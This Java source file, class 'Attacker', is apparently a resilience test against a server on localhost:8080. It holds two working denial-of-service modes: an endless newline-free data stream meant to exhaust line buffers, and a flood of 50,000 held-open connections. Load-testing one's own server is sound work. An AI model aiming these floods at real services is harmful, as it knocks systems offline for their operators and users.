package main.java;

import java.io.OutputStream;
import java.net.Socket;
import java.util.ArrayList;
import java.util.List;

public class Attacker {
    public static void main(String[] args) throws Exception {
        String mode = args[0];
        if (mode.equals("nonewline")) {
            try (Socket s = new Socket("localhost", 8080)) {
                OutputStream out = s.getOutputStream();
                byte[] chunk = "A".repeat(8192).getBytes();
                while (true) {
                    // never sends '\n'
                    out.write(chunk);
                }
            }
        } else if (mode.equals("connections")) {
            List<Socket> held = new ArrayList<>();
            for (int i = 0; i < 50000; i++) {
                held.add(new Socket("localhost", 8080));
            }
            // hold them open
            Thread.sleep(60_000);
        }
    }
}
